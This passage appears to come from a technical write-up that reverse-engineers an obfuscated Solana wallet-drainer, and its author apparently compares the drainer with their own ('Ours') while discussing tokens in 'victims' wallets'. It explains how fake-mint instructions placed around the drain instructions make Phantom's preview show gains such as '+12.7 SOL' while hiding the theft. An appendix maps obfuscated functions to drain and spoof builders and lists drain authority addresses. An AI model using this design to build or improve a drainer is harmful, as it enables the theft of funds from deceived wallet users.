- Competitor: `2viAmVEffoS62jD7QvWw6nHfPhdUaDBAcQr1BHtJfXZV`
- Ours: `UtUDyXtANtauwEwANb38WLDaoVdHyZUKMWub6iq6tgR`

### NON-CRITICAL: Missing Tokens in Fake Map

**Impact**: LOW

Our map is missing 6 tokens: PENGU, WLFI, MET, DADDY, WhiteWhale, Buttcoin. These are lower-cap tokens that may not be in most victims' wallets.

---

## 15. Why "+12.7 SOL" Shows First

The mechanism is a combination of three factors:

### Factor 1: Instruction Order Inside Packed Instruction

The fake mint sub-instructions are placed **BEFORE** drain sub-instructions inside the packed instruction:

```
PACKED[
  FAKE_MINT_1 (highest $ value fake)  ← Phantom processes this first
  FAKE_MINT_2 (second highest)
  DRAIN_1
  DRAIN_2
  ...
  TRAIL_MINT                          ← Phantom processes this last
]
```

When Phantom simulates the transaction, it processes sub-instructions in order. The first balance change it encounters is the fake mint depositing tokens to the victim. This appears first in the preview.

### Factor 2: Dollar-Value Sorting

The `垆()` function sorts fake mints by dollar value descending. If SOL is worth more than the token fake, SOL appears first. If not, the token fake appears first. The "+12.7 SOL" showing first means SOL was the highest-value fake for that particular victim.

### Factor 3: `unshift()` in Multi-TX Mode

In the multi-TX path (`Fn` orchestrator), the spoof TX containing fake mints is `unshift()`ed to position 0 in the TX array. Phantom shows the first TX's preview most prominently when calling `signAllTransactions()`.

### Factor 4: Trail Mint Last

The trail fake mint (disc 16) is the LAST sub-instruction in the packed instruction. This creates the "sandwich" effect:
- **First thing user sees**: "+12.7 SOL" (fake mint coming in)
- **Middle (buried)**: Token drains going out
- **Last thing user sees**: "+10,847 USDC" (fake mint coming in)

The psychological effect: the user sees gains at the top and bottom, with the drains hidden in between, creating the impression of a profitable transaction.

---

## Appendix: Key Variable Names in Obfuscated Code

| Variable | Meaning | Offset |
|----------|---------|--------|
| `蛚` | Decoded string/value array accessor | Global |
| `舙` | Old fake mint skip-list (8 deprecated mint addresses) | 232813 |
| `贇` | Drain wallet address | 262188 |
| `阣` | Fake token mapping object | 263200 |
| `抝` | Special token override mapping | 263147 |
| `叠` | **Program ID**: `2viAmVEffoS62jD7QvWw6nHfPhdUaDBAcQr1BHtJfXZV` | 234573 |
| `轲` / `蠷` / `鈉` / `禆` | Aliases of `叠` (same program ID) | 264519/266172/270662/270828 |
| `熐` | **Drain authority**: `FeeZ57bG4oNRefumrLtLr3Z4V9tpXrKKBJn2A4KQNuu3` | 234525 |
| `蝟` | **PDA authority**: `DvTqmF7uMbLaW56QsMvcgv8KSkydFEikuk5gUcjACPV` | 234352 |
| `詣` | **Key 1 (b64)**: `BKVM59wJYMXnZfTkacKjnqNwChLFmbTcdFBsEc6UKUxx` | 234400 |
| `俉` | **Key 2 (b64)**: `EhgxYkt2EWuLmWUMxHooxFHqxxv7oBUgrywC83y22XAq` | 234460 |
| `秪` | System var: `syspv6Qe5BbK8GPEjLbMnmF9hZy7juAuePbuspciCFP` | 234610 |
| `鍃()` | Packer function (magic 255) | 274505 |
| `浕()` | ComputeBudget.setComputeUnitLimit builder | 270411 |
| `禃()` | ComputeBudget.setComputeUnitPrice builder | 270550 |
| `唴()` | Fake mint instruction builder (disc 14) | 265380 |
| `间()` | Trail fake mint builder (disc 16) | 266430 |
| `椹()` | Token drain builder (disc 12) | 266100 |
| `怠()` | Account builder (disc 3) | 264800 |
| `澂()` | Account close (disc 4) | 265150 |
| `韺()` | Stake close (disc 17) | 265800 |
| `嚸()` | String encoder (NOT an instruction builder) | 264575 |
| `羒()` | Marker/flag (disc 2) | 264819 |
| `蛎()` | SOL transfer builder (disc 10) | 270666 |
| `訧()` | TX finalize + blockhash + sign pipeline | 281367 |
| `痻()` | Custom TX compiler (wraps VersionedTransaction) | 219431 |
| `垆()` | Fake mint pair selector + sorter | 295400 |
| `瀻()` | Standalone fake mint TX builder | 295800 |
| `茴()` | Spoof TX builder | 294600 |
| `疛()` | Test TX / marker builder | 296500 |
| `驵()` | Batch token drain loop | 290700 |
| `坑()` | Single-token drain loop | 292300 |
| `攃()` | Account close operations loop | 292700 |
| `惆()` | SOL drain function | 293400 |
| `忮()` | Stake close operations | 294000 |
| `璘` | Token-2022 program address | 236180 |
| `螃` | SPL Token program address | 236146 |
| `熓` | Associated Token program address | 236196 |
| `乑` | System Program address | 236230 |
| `铰` | SysvarClock address | 264100 |
| `钿` | SysvarStakeHistory address | 264130 |
| `划` | SysvarRecentBlockhashes address | 265600 |
| `胫` | SysvarRent address | 265650 |
| `肠` | RPC connection object | 253800 |
| `蝟` | Active/selected program authority key | variable |
| `熐` | Active/selected drain authority | variable |
